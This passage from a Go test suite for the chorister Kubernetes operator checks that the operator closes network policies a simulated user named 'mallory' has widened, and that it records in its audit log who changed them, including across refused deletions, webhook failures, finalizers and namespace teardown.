		Entry("in a policy within the domain", "allow-same-namespace"),
		Entry("in one of a declared way", "allow-egress-to-auth-8080"))

	// changesAt makes a change right after the nth time that chorister saves the status of an object of the kind of obj, and says whether it came to that.
	changesAt := func(nth int, kind client.Object, change func() bool) *bool {
		saves, done := 0, false
		c = interceptor.NewClient(c, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
			err := inner.SubResource(sub).Update(ctx, o, options...)
			if err != nil || reflect.TypeOf(o) != reflect.TypeOf(kind) {
				return err
			}
			if saves++; saves == nth {
				done = change()
			}
			return nil
		}})
		return &done
	}
	noEgress := func(network *choristerv1alpha1.ChoNetwork) {
		network.Spec.Egress = nil
		Expect(k8sClient.Update(ctx, network)).To(Succeed())
	}
	noWay := func(spec *choristerv1alpha1.ChoApplicationSpec) { spec.Domains[0].Consumes = nil }
	DescribeTable("name who did it, also in what chorister is about to delete or to write itself", func(edit func(*choristerv1alpha1.ChoApplicationSpec), isolated bool, name string, isLogDown bool) {
		reached := 0
		for nth := 1; nth <= 3; nth++ {
			run++
			app := newApp()
			app.Spec.Domains[0].Consumes[0].Services = []string{"api", "more"}
			app.Spec.Domains[1].Supplies.Services = []string{"api", "more"}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			settle(app)
			said()
			log.Events = nil
			if edit(&app.Spec); isolated {
				app.Annotations = map[string]string{choristerv1alpha1.IsolateAnnotationPrefix + "pay": "true"}
			}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			aPast()
			before := c
			done := changesAt(nth, app, func() bool {
				policy := &networkingv1.NetworkPolicy{}
				return k8sClient.Get(ctx, keyOf(app.Name+"-pay", name), policy) == nil && opens(policy) == nil
			})
			log.broken = isLogDown
			_ = reconcileOnce(app) // Perhaps it has to look again.
			c = before
			for range 2 {
				_ = reconcileOnce(app)
			}
			policy := &networkingv1.NetworkPolicy{}
			if err := k8sClient.Get(ctx, keyOf(app.Name+"-pay", name), policy); err == nil {
				Expect(policy.Spec.Egress).NotTo(ContainElement(networkingv1.NetworkPolicyEgressRule{}), "it is closed, whatever the log does")
			} else {
				Expect(apierrors.IsNotFound(err)).To(BeTrue())
			}
			log.broken = false
			settle(app)
			if !*done {
				continue
			}
			reached++
			var all []map[string]string
			for _, e := range log.GetEvents() {
				if e.Action == actionRulesChanged {
					all = append(all, e.Details)
				}
			}
			Expect(all).To(ConsistOf(And(HaveKeyWithValue("client", HavePrefix("mallory at ")), HaveKeyWithValue("found.NetworkPolicy."+name, ContainSubstring(`{}]`)),
				HaveKeyWithValue("changed", HavePrefix("NetworkPolicy "+app.Name+"-pay/"+name+" was changed.")))), "after save %d", nth)
		}
		Expect(reached).To(BeNumerically(">", 0))
	},
		Entry("a way that is taken out", noWay, false, "allow-egress-to-auth-8080", false),
		Entry("a way that is taken out while the log is down", noWay, false, "allow-egress-to-auth-8080", true),
		Entry("a way that gets narrower", func(spec *choristerv1alpha1.ChoApplicationSpec) {
			spec.Domains[0].Consumes[0].Services = []string{"api"}
		}, false, "allow-egress-to-auth-8080", false),
		Entry("a way out of a domain that somebody isolates", func(*choristerv1alpha1.ChoApplicationSpec) {}, true, "allow-egress-to-auth-8080", false),
		Entry("what stays when a way is taken out", noWay, false, "allow-same-namespace", false))

	DescribeTable("name who opened a rule of a ChoNetwork that chorister is about to delete or to write itself", func(edit func(*choristerv1alpha1.ChoNetwork), isLogDown bool) {
		app := newApp()
		settle(app)
		network := newNetwork(app.Name)
		settle(network)
		reached := 0
		for nth := range 4 {
			network.Spec.Egress = &choristerv1alpha1.NetworkEgressSpec{Allowlist: []string{"api.example.com"}}
			Expect(k8sClient.Update(ctx, network)).To(Succeed())
			settle(network)
			said()
			log.Events = nil
			opensEgress := func() bool {
				policy := cilium("CiliumNetworkPolicy", "", "")
				if k8sClient.Get(ctx, keyOf(network.Namespace, "out-egress"), policy) != nil {
					return false
				}
				policy.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"all"}}}
				return k8sClient.Update(ctx, policy, client.FieldOwner("mallory")) == nil
			}
			aPast()
			edit(network)
			before, done := c, ptr.To(true)
			if log.broken = isLogDown; nth == 0 {
				Expect(opensEgress()).To(BeTrue())
			} else {
				done = changesAt(nth, network, opensEgress)
			}
			look := func() {
				_, _ = (&ChoNetworkReconciler{Client: everythingPromoted{SavesStatus(c)}, Scheme: c.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(network)})
			}
			look() // Perhaps it has to look again.
			c = before
			look()
			look()
			policy := cilium("CiliumNetworkPolicy", "", "")
			if err := k8sClient.Get(ctx, keyOf(network.Namespace, "out-egress"), policy); err == nil {
				Expect(fmt.Sprint(policy.Object["spec"])).NotTo(ContainSubstring("toEntities:[all]"), "it is closed, whatever the log does")
			} else {
				Expect(apierrors.IsNotFound(err)).To(BeTrue())
			}
			log.broken = false
			for range 3 {
				look()
			}
			if *done {
				reached++
				var all []map[string]string
				for _, e := range log.GetEvents() {
					if e.Action == actionRulesChanged {
						all = append(all, e.Details)
					}
				}
				Expect(all).To(ConsistOf(And(HaveKeyWithValue("client", HavePrefix("mallory at ")), HaveKeyWithValue("found.CiliumNetworkPolicy.out-egress", ContainSubstring(`"toEntities":["all"]`)))), "after save %d", nth)
			}
			if err := k8sClient.Get(ctx, client.ObjectKeyFromObject(network), network); apierrors.IsNotFound(err) {
				network = newNetwork(app.Name)
				settle(network)
			} else {
				Expect(err).NotTo(HaveOccurred())
			}
		}
		Expect(reached).To(BeNumerically(">", 1))
	},
		Entry("when nobody declares it any more", noEgress, false),
		Entry("when nobody declares it any more and the log is down", noEgress, true),
		Entry("when somebody deletes the ChoNetwork", func(network *choristerv1alpha1.ChoNetwork) { Expect(k8sClient.Delete(ctx, network)).To(Succeed()) }, false),
		Entry("when somebody deletes the ChoNetwork and the log is down", func(network *choristerv1alpha1.ChoNetwork) { Expect(k8sClient.Delete(ctx, network)).To(Succeed()) }, true))

	DescribeTable("name who did it, also when that comes right before chorister deletes the namespace", func(what string, change func(*networkingv1.NetworkPolicy) error, then string) {
		app := newApp()
		settle(app)
		said()
		namespace := app.Name + "-auth"
		if what == "application" {
			Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		} else {
			app.Spec.Domains = app.Spec.Domains[:1]
			app.Spec.Domains[0].Consumes = nil
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
		}
		times := 0
		Expect(app.Status.NamespaceUIDs).To(HaveKey("auth"))
		aPast() // The API server notes only the second in which chorister wrote that, and mallory did.
		c = interceptor.NewClient(c, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
			err := inner.SubResource(sub).Update(ctx, o, options...)
			if app, ok := o.(*choristerv1alpha1.ChoApplication); ok && err == nil && app.Status.NamespaceUIDs["auth"] == "" && times < 9 { // Next is the deletion.
				policy := &networkingv1.NetworkPolicy{}
				if k8sClient.Get(ctx, keyOf(namespace, "default-deny"), policy) == nil {
					times++
					log.broken = times == 1
					Expect(change(policy)).To(Succeed())
				}
			}
			return err
		}})
		ns := &corev1.Namespace{}
		look := func() { // Its error says that it waits for the namespaces, which stay for good in envtest.
			apps.Client = SavesStatus(c)
			_, _ = apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		}
		look()
		Expect(times).To(BeNumerically(">", 0))
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
		Expect(ns.DeletionTimestamp).NotTo(BeNil(), "whoever goes on changing it doesn't keep it")
		Expect(k8sClient.DeleteAllOf(ctx, &networkingv1.NetworkPolicy{}, client.InNamespace(namespace))).To(Succeed()) // as the controller of namespaces does
		log.broken = false
		look()

		var all []map[string]string
		for _, e := range log.GetEvents() {
			if e.Action == actionRulesChanged {
				Expect(e.Domain).To(Equal("auth"))
				all = append(all, e.Details)
			}
		}
		Expect(all).NotTo(BeEmpty())
		if then == "was changed" {
			Expect(all[0]).To(And(HaveKeyWithValue("client", HavePrefix("mallory at ")), HaveKeyWithValue("found.NetworkPolicy.default-deny", ContainSubstring(`"egress":[{}]`))))
		}
		for _, one := range said() {
			Expect(one).To(HavePrefix("auth: NetworkPolicy " + namespace + "/default-deny " + then + "."))
		}
	},
		Entry("of a domain that was taken out", "domain", opens, "was changed"),
		Entry("of an application that is being deleted", "application", opens, "was changed"),
		Entry("and is the end of the policy", "domain", func(policy *networkingv1.NetworkPolicy) error { return k8sClient.Delete(ctx, policy) }, "was deleted"))

	Describe("at the end of a rule", func() {
		lookAt := func(obj client.Object) error {
			if app, is := obj.(*choristerv1alpha1.ChoApplication); is {
				apps.Client = SavesStatus(c)
				_, err := apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
				return err
			}
			_, err := (&ChoNetworkReconciler{Client: everythingPromoted{SavesStatus(c)}, Scheme: c.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(obj)})
			return err
		}
		changes := func() (all []map[string]string) {
			for _, e := range log.GetEvents() {
				if e.Action == actionRulesChanged {
					all = append(all, e.Details)
				}
			}
			return all
		}
		egressOf := func(network *choristerv1alpha1.ChoNetwork) *unstructured.Unstructured {
			policy := cilium("CiliumNetworkPolicy", "", "")
			if err := k8sClient.Get(ctx, keyOf(network.Namespace, "out-egress"), policy); err != nil {
				Expect(apierrors.IsNotFound(err)).To(BeTrue())
				return nil
			}
			return policy
		}
		opensEgress := func(network *choristerv1alpha1.ChoNetwork) {
			policy := egressOf(network)
			policy.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"all"}}}
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner("mallory"))).To(Succeed())
		}
		start := func() *choristerv1alpha1.ChoNetwork {
			app := newApp()
			settle(app)
			network := newNetwork(app.Name)
			settle(network)
			said()
			aPast()
			return network
		}
		noWebhook := apierrors.NewInternalError(fmt.Errorf("conversion webhook failed"))
		byMallory := HaveKeyWithValue("client", HavePrefix("mallory at "))

		It("accuse nobody if Kubernetes deletes them before their ChoNetwork, as somebody asked for", func() {
			network := start()
			Expect(k8sClient.Delete(ctx, network, client.PropagationPolicy(metav1.DeletePropagationForeground))).To(Succeed())
			for _, name := range []string{"out-egress", "out-ingress"} {
				Expect(k8sClient.Delete(ctx, cilium("CiliumNetworkPolicy", network.Namespace, name))).To(Succeed()) // as the garbage collector does
			}
			_, _ = lookAt(network), lookAt(network)
			Expect(changes()).To(BeEmpty())
		})

		It("don't keep a ChoNetwork that has no room for what somebody did to them", func() {
			network := start()
			hosts := func(n int) error {
				one := network.DeepCopy()
				one.Spec.Egress.Allowlist = nil
				for i := range n {
					one.Spec.Egress.Allowlist = append(one.Spec.Egress.Allowlist, fmt.Sprintf("h%06d.example.com", i))
				}
				return k8sClient.Update(ctx, one)
			}
			fits, tooMany := 70_000, 73_000
			for tooMany-fits > 20 {
				if n := (fits + tooMany) / 2; hosts(n) == nil {
					fits = n
					Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(network), network)).To(Succeed())
				} else {
					tooMany = n
				}
			}
			Expect(hosts(fits - 20)).To(Succeed()) // Its deletion has room, an event doesn't.
			opensEgress(network)
			Expect(k8sClient.Delete(ctx, network)).To(Succeed())
			for range 4 {
				_ = lookAt(network)
			}
			Expect(apierrors.IsNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(network), network))).To(BeTrue())
			Expect(changes()).To(ConsistOf(byMallory))
		})

		DescribeTable("close although another one can't be read", func(isDeleted bool) {
			network := start()
			unreadable := false
			c = interceptor.NewClient(c, interceptor.Funcs{Get: func(ctx context.Context, inner client.WithWatch, k client.ObjectKey, o client.Object, options ...client.GetOption) error {
				if unreadable && o.GetObjectKind().GroupVersionKind().Kind == "HTTPRoute" {
					return noWebhook
				}
				return inner.Get(ctx, k, o, options...)
			}, Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
				if isDeleted && o.GetObjectKind().GroupVersionKind().Kind == "HTTPRoute" {
					unreadable = true
					return noWebhook
				}
				if o.GetName() == "out-egress" && !unreadable {
					return apierrors.NewConflict(schema.GroupResource{Resource: "ciliumnetworkpolicies"}, "out-egress", fmt.Errorf("so that it comes after the HTTPRoute"))
				}
				return inner.Delete(ctx, o, options...)
			}, SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				err := inner.SubResource(sub).Update(ctx, o, options...)
				n, is := o.(*choristerv1alpha1.ChoNetwork)
				if !is || err != nil || unreadable || egressOf(network) == nil {
					return err
				}
				if entry, known := n.Status.Rules.Written["CiliumNetworkPolicy/"+network.Namespace+"/out-egress"]; isDeleted || known && entry == "" {
					opensEgress(network)
					unreadable = !isDeleted
				}
				return err
			}})
			if isDeleted {
				Expect(k8sClient.Delete(ctx, network)).To(Succeed())
			} else {
				network.Spec.Egress, network.Spec.Ingress = nil, nil
				Expect(k8sClient.Update(ctx, network)).To(Succeed())
			}
			for range 6 {
				_ = lookAt(network)
			}
			Expect(unreadable).To(BeTrue())
			Expect(egressOf(network)).To(BeNil())
		}, Entry("when nobody declares them any more", false), Entry("when somebody deletes the ChoNetwork", true))

		It("are on record with who changed them after chorister was refused to delete them", func() {
			network := start()
			isRefused := true
			c = interceptor.NewClient(c, interceptor.Funcs{Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
				if isRefused && o.GetName() == "out-egress" {
					return apierrors.NewForbidden(schema.GroupResource{Resource: "ciliumnetworkpolicies"}, "out-egress", fmt.Errorf("a webhook says no"))
				}
				return inner.Delete(ctx, o, options...)
			}})
			noEgress(network)
			_ = lookAt(network)
			opensEgress(network)
			_ = lookAt(network)
			isRefused = false
			_, _ = lookAt(network), lookAt(network)
			Expect(egressOf(network)).To(BeNil())
			Expect(changes()).To(ConsistOf(byMallory))
		})

		DescribeTable("are on record with who changed them after chorister was refused to change them for an application", func(edit func(*choristerv1alpha1.ChoApplicationSpec)) {
			app := newApp()
			app.Spec.Domains[0].Consumes[0].Services = []string{"api", "more"}
			app.Spec.Domains[1].Supplies.Services = []string{"api", "more"}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			settle(app)
			said()
			isRefused, name := true, "allow-egress-to-auth-8080"
			refusal := func(o client.Object) error {
				if isRefused && o.GetName() == name {
					return apierrors.NewForbidden(schema.GroupResource{Resource: "networkpolicies"}, name, fmt.Errorf("a webhook says no"))
				}
				return nil
			}
			c = interceptor.NewClient(c, interceptor.Funcs{Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
				if err := refusal(o); err != nil {
					return err
				}
				return inner.Delete(ctx, o, options...)
			}, Update: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.UpdateOption) error {
				if err := refusal(o); err != nil {
					return err
				}
				return inner.Update(ctx, o, options...)
			}})
			edit(&app.Spec)
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			_ = lookAt(app)
			aPast()
			policy := &networkingv1.NetworkPolicy{}
			Expect(k8sClient.Get(ctx, keyOf(app.Name+"-pay", name), policy)).To(Succeed())
			Expect(opens(policy)).To(Succeed())
			_ = lookAt(app)
			isRefused = false
			_, _, _ = lookAt(app), lookAt(app), lookAt(app)
			Expect(changes()).To(ConsistOf(byMallory))
		}, Entry("to delete them", noWay), Entry("to make them narrower", func(spec *choristerv1alpha1.ChoApplicationSpec) {
			spec.Domains[0].Consumes[0].Services = []string{"api"}
		}))

		DescribeTable("are on record once, right before chorister deletes their namespace", func(what string) {
			app := newApp()
			settle(app)
			said()
			namespace, isDone, isConflict := app.Name+"-auth", false, false
			Expect(k8sClient.Delete(ctx, app)).To(Succeed())
			aPast()
			c = interceptor.NewClient(c, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				app, is := o.(*choristerv1alpha1.ChoApplication)
				if is = is && app.Status.NamespaceUIDs["auth"] == ""; is && isDone && !isConflict && what == "conflict" {
					isConflict = true
					return apierrors.NewConflict(schema.GroupResource{Resource: "choapplications"}, app.Name, fmt.Errorf("made up"))
				}
				if err := inner.SubResource(sub).Update(ctx, o, options...); err != nil || !is || isDone {
					return err
				}
				isDone = true
				policy := &networkingv1.NetworkPolicy{}
				Expect(k8sClient.Get(ctx, keyOf(namespace, "allow-same-namespace"), policy)).To(Succeed())
				Expect(opens(policy)).To(Succeed())
				if what == "gone" { // Somebody deletes the namespace, and its controller has only begun.
					Expect(k8sClient.Delete(ctx, &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: namespace}})).To(Succeed())
					Expect(k8sClient.Delete(ctx, deny(namespace))).To(Succeed())
				}
				return nil
			}})
			for range 4 {
				_ = lookAt(app)
			}
			Expect(isDone).To(BeTrue())
			Expect(isConflict).To(Equal(what == "conflict"))
			Expect(changes()).To(ConsistOf(And(byMallory, HaveKeyWithValue("changed", HavePrefix("NetworkPolicy "+namespace+"/allow-same-namespace was changed.")))))
		}, Entry("also if saving that has to be tried again", "conflict"), Entry("also if somebody deletes the namespace at that moment", "gone"))

		It("don't keep a namespace that chorister deletes, if one can't be read just before", func() {
			app := newApp()
			settle(app)
			said()
			namespace, failed := app.Name+"-auth", 0
			takeOut(app)
			isLetGo := false
			c = interceptor.NewClient(c, interceptor.Funcs{
				SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
					err := inner.SubResource(sub).Update(ctx, o, options...)
					app, is := o.(*choristerv1alpha1.ChoApplication)
					isLetGo = isLetGo || err == nil && is && app.Status.NamespaceUIDs["auth"] == ""
					return err
				},
				Get: func(ctx context.Context, inner client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
					if _, is := o.(*unstructured.Unstructured); is && isLetGo && key == keyOf(namespace, "allow-same-namespace") {
						failed++
						return noWebhook
					}
					return inner.Get(ctx, key, o, options...)
				}})
			_ = lookAt(app)
			Expect(failed).To(BeNumerically(">", 0))
			ns := &corev1.Namespace{}
			Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
			Expect(ns.DeletionTimestamp).NotTo(BeNil())
		})

		It("are on record with who opened them when a sandbox needs them no more", func() {
			reached := 0
			for nth := 1; nth <= 2; nth++ {
				run++
				app := newApp()
				settle(app)
				sandbox := newSandbox(app.Name)
				settle(sandbox)
				namespace := app.Name + "-pay-sandbox-al"
				// Without StackGres nothing runs for it. The policies come with the object.
				db := &choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: "main"},
					Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: "pay", Engine: "postgres"}}
				Expect(k8sClient.Create(ctx, db)).To(Succeed())
				settle(sandbox)
				policy := cilium("CiliumNetworkPolicy", "", "")
				Expect(k8sClient.Get(ctx, keyOf(namespace, compiler.DatabasePolicy), policy)).To(Succeed())
				log.Events = nil
				Expect(k8sClient.Delete(ctx, db)).To(Succeed())
				aPast()
				undo := c
				done := changesAt(nth, sandbox, func() bool {
					if k8sClient.Get(ctx, keyOf(namespace, compiler.DatabasePolicy), policy) != nil {
						return false
					}
					policy.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"all"}}}
					return k8sClient.Update(ctx, policy, client.FieldOwner("mallory")) == nil
				})
				_ = reconcileOnce(sandbox) // Perhaps it has to look again.
				c = undo
				for range 3 {
					_ = reconcileOnce(sandbox)
				}
				Expect(apierrors.IsNotFound(k8sClient.Get(ctx, keyOf(namespace, compiler.DatabasePolicy), policy))).To(BeTrue())
				if *done {
					reached++
					Expect(changes()).To(ConsistOf(And(byMallory, HaveKeyWithValue("changed", ContainSubstring(compiler.DatabasePolicy+" was changed")))), "after save %d", nth)
				}
			}
			Expect(reached).To(BeNumerically(">", 0))
		})

		It("are on record with who opened the one that isolated a domain that waits for its end", func() {
			reached := 0
			for nth := 1; nth <= 3; nth++ {
				run++
				app := newApp()
				app.Annotations = map[string]string{choristerv1alpha1.IsolateAnnotationPrefix + "auth": "true"}
				Expect(k8sClient.Update(ctx, app)).To(Succeed())
				approved(app)
				settle(app)
				namespace, name := app.Name+"-auth", compiler.CompileIsolated(app, "auth").GetName()
				Expect(k8sClient.Create(ctx, &corev1.PersistentVolumeClaim{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: "data", Labels: map[string]string{"stackgres.io/cluster-name": "auth-main"}},
					Spec: corev1.PersistentVolumeClaimSpec{AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
						Resources: corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("1Gi")}}}})).To(Succeed())
				takeOut(app)
				for range 3 {
					Expect(reconcileOnce(app)).NotTo(Succeed(), "it waits for its last backup")
				}
				policy := cilium("CiliumNetworkPolicy", "", "")
				Expect(k8sClient.Get(ctx, keyOf(namespace, name), policy)).To(Succeed())
				log.Events = nil
				app.Annotations = nil
				Expect(k8sClient.Update(ctx, app)).To(Succeed())
				aPast()
				undo := c
				done := changesAt(nth, app, func() bool {
					if k8sClient.Get(ctx, keyOf(namespace, name), policy) != nil {
						return false
					}
					policy.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"all"}}}
					return k8sClient.Update(ctx, policy, client.FieldOwner("mallory")) == nil
				})
				_ = reconcileOnce(app)
				c = undo
				for range 3 {
					_ = reconcileOnce(app)
				}
				Expect(apierrors.IsNotFound(k8sClient.Get(ctx, keyOf(namespace, name), policy))).To(BeTrue())
				if *done {
					reached++
					Expect(changes()).To(ConsistOf(And(byMallory, HaveKeyWithValue("changed", ContainSubstring(name+" was changed")))), "after save %d", nth)
				}
			}
			Expect(reached).To(BeNumerically(">", 0))
		})
	})

	It("call a binding chorister's own from the moment chorister makes it", func() {
		app := newApp()
		member := &choristerv1alpha1.ChoDomainMembership{ObjectMeta: metav1.ObjectMeta{Name: app.Name + "-early", Namespace: "default"},
			Spec: choristerv1alpha1.ChoDomainMembershipSpec{Application: app.Name, Domain: "pay", Identity: "a@example.com", Role: "developer"}}
		Expect(k8sClient.Create(ctx, member)).To(Succeed())
		looks := 0
		between := interceptor.NewClient(c, interceptor.Funcs{Create: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.CreateOption) error {
			err := inner.Create(ctx, o, options...)
			if _, ok := o.(*rbacv1.RoleBinding); ok && err == nil {
				looks++
				settle(app)
			}
			return err
		}})
		memberships := &ChoDomainMembershipReconciler{Client: between, Scheme: c.Scheme(), AuditLogger: log}
		reconcileMember := func() {
			_, err := memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
			ExpectWithOffset(1, err).NotTo(HaveOccurred())
			ExpectWithOffset(1, client.IgnoreNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(member), member))).To(Succeed())
		}
		DeferCleanup(func() {
			Expect(k8sClient.Delete(ctx, member)).To(Succeed())
			reconcileMember()
		})
		reconcileMember()
		Expect(meta.FindStatusCondition(member.Status.Conditions, "Ready").Reason).To(Equal("WaitingForNamespace"), "the domain has none yet")
		settle(app)
		reconcileMember()
		Expect(looks).NotTo(BeZero())
		Expect(member.Status.Phase).To(Equal(membershipActive))
		Expect(said()).To(BeEmpty())
	})

	It("aren't called gone while they are being deleted and still count", func() {
		keep := []string{"mine.example.com/keep"}
		held := func(o client.Object) {
			o.SetFinalizers(keep)
			ExpectWithOffset(1, k8sClient.Create(ctx, o)).To(Succeed())
			DeferCleanup(func() {
				Expect(client.IgnoreNotFound(k8sClient.Patch(ctx, o, client.RawPatch(types.MergePatchType, []byte(`{"metadata":{"finalizers":null}}`))))).To(Succeed())
				Expect(client.IgnoreNotFound(k8sClient.Delete(ctx, o))).To(Succeed())
			})
		}
		letGo := func(o client.Object) {
			ExpectWithOffset(1, k8sClient.Patch(ctx, o, client.RawPatch(types.MergePatchType, []byte(`{"metadata":{"finalizers":null}}`)))).To(Succeed())
			ExpectWithOffset(1, apierrors.IsNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(o), o))).To(BeTrue())
		}
		app := newApp()
		sandbox := newSandbox(app.Name)
		settle(app)
		settle(sandbox)
		said()
		own, production := sandbox.Status.Namespace, app.Name+"-pay"
		binding := func(name string) *rbacv1.RoleBinding {
			return &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: own, Name: name}, RoleRef: rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "ClusterRole", Name: "view"},
				Subjects: []rbacv1.Subject{{Kind: rbacv1.UserKind, APIGroup: rbacv1.GroupName, Name: "eve@example.com"}}}
		}
		rights := func() *metav1.Condition {
			return meta.FindStatusCondition(sandbox.Status.Conditions, onlyMemberships.condition)
		}

		By("counting a known RoleBinding and a known policy until nothing is left of them")
		known, policy := binding("known"), cilium("CiliumNetworkPolicy", own, "mine")
		held(known)
		held(policy)
		settle(sandbox)
		Expect(said()).To(ConsistOf("pay: ForeignRoleBindingFound RoleBinding "+own+"/known", "pay: ForeignNetworkPolicyFound CiliumNetworkPolicy "+own+"/mine"))
		Expect(k8sClient.Delete(ctx, known)).To(Succeed())
		Expect(k8sClient.Delete(ctx, policy)).To(Succeed())
		settle(sandbox)
		Expect(said()).To(BeEmpty(), "that somebody deletes them is no change of what they do")
		Expect(rights().Status).To(Equal(metav1.ConditionFalse))
		Expect(rights().Message).To(ContainSubstring("RoleBinding " + own + "/known (it was deleted, but it is still there and counts, because of the finalizer mine.example.com/keep)"))
		Expect(isolated(sandbox.Status.Conditions).Status).To(Equal(metav1.ConditionFalse))
		Expect(isolated(sandbox.Status.Conditions).Message).To(ContainSubstring("/mine (it was deleted, but it is still there and counts, because of the finalizer mine.example.com/keep)"))

		By("naming what somebody changes of them meanwhile")
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		policy.Object["spec"].(map[string]any)["ingress"] = []any{map[string]any{"fromEntities": []any{"all"}}}
		Expect(k8sClient.Update(ctx, policy)).To(Succeed())
		settle(sandbox)
		Expect(said()).To(Equal([]string{"pay: ForeignNetworkPolicyFound CiliumNetworkPolicy " + own + "/mine"}))
		letGo(known)
		letGo(policy)
		settle(sandbox)
		Expect(said()).To(ConsistOf("pay: ForeignRoleBindingGone RoleBinding "+own+"/known", "pay: ForeignNetworkPolicyGone CiliumNetworkPolicy "+own+"/mine"))
		Expect(rights().Status).To(Equal(metav1.ConditionTrue))

		By("naming what was deleted before chorister saw it for the first time")
		hidden, posing := binding("hidden"), cilium("CiliumNetworkPolicy", production, "posing")
		posing.SetLabels(map[string]string{labelManagedBy: managedByApplication})
		for _, o := range []client.Object{hidden, posing} {
			held(o)
			Expect(k8sClient.Delete(ctx, o)).To(Succeed())
		}
		settle(sandbox)
		Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingFound RoleBinding " + own + "/hidden"}))
		settle(app)
		Expect(said()).To(Equal([]string{"pay: ForeignNetworkPolicyFound CiliumNetworkPolicy " + production + "/posing"}))
		letGo(hidden)
		letGo(posing)
		settle(sandbox)
		settle(app)
		said()

		By("saying that a policy of chorister itself is still there when nobody declares it any more")
		link, opens := &networkingv1.NetworkPolicy{}, "allow-egress-to-auth-8080"
		Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: production, Name: opens}, link)).To(Succeed())
		link.SetFinalizers(keep)
		Expect(k8sClient.Update(ctx, link)).To(Succeed())
		settle(app)
		Expect(said()).To(BeEmpty())
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		webhook = putsBack(link)
		for range 3 {
			Expect(reconcileOnce(app)).To(Succeed())
		}
		Expect(said()).To(BeEmpty(), "a deletion takes a moment")
		heldAfter = 0
		DeferCleanup(func() { heldAfter = time.Minute })
		Expect(reconcileOnce(app)).To(Succeed())
		found := log.GetEvents()
		Expect(said()).To(Equal([]string{"pay: ForeignNetworkPolicyFound NetworkPolicy " + production + "/" + opens}))
		Expect(found[0].Details["held"]).To(Equal("chorister deleted it, but it is still there and counts, because of the finalizer mine.example.com/keep"))
		Expect(reconcileOnce(app)).To(Succeed())
		Expect(meta.FindStatusCondition(app.Status.Conditions, conditionNetworkIsolated).Message).To(ContainSubstring(opens + " (chorister deleted it, but it is still there"))

		By("emptying it, which closes the way as well")
		webhook = nil
		settle(app)
		Expect(said()).To(ConsistOf("pay: ForeignNetworkPolicyGone NetworkPolicy "+production+"/"+opens, "pay: HeldObjectEmptied NetworkPolicy "+production+"/"+opens+
			" (chorister deleted it, but it is still there, because of the finalizer mine.example.com/keep. It opens nothing any more. What it closes stays closed)"))
		selects := link.Spec.PodSelector
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(link), link)).To(Succeed())
		Expect(link.Spec).To(Equal(networkingv1.NetworkPolicySpec{PodSelector: selects, PolicyTypes: []networkingv1.PolicyType{networkingv1.PolicyTypeEgress}}))
		Expect(link.Finalizers).To(Equal(keep), "that belongs to somebody else")
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue))

		By("emptying it once more when somebody puts something into it")
		open(link)
		settle(app)
		again := log.GetEvents()
		Expect(said()).To(ContainElement(HavePrefix("pay: HeldObjectEmptied NetworkPolicy " + production + "/" + opens)))
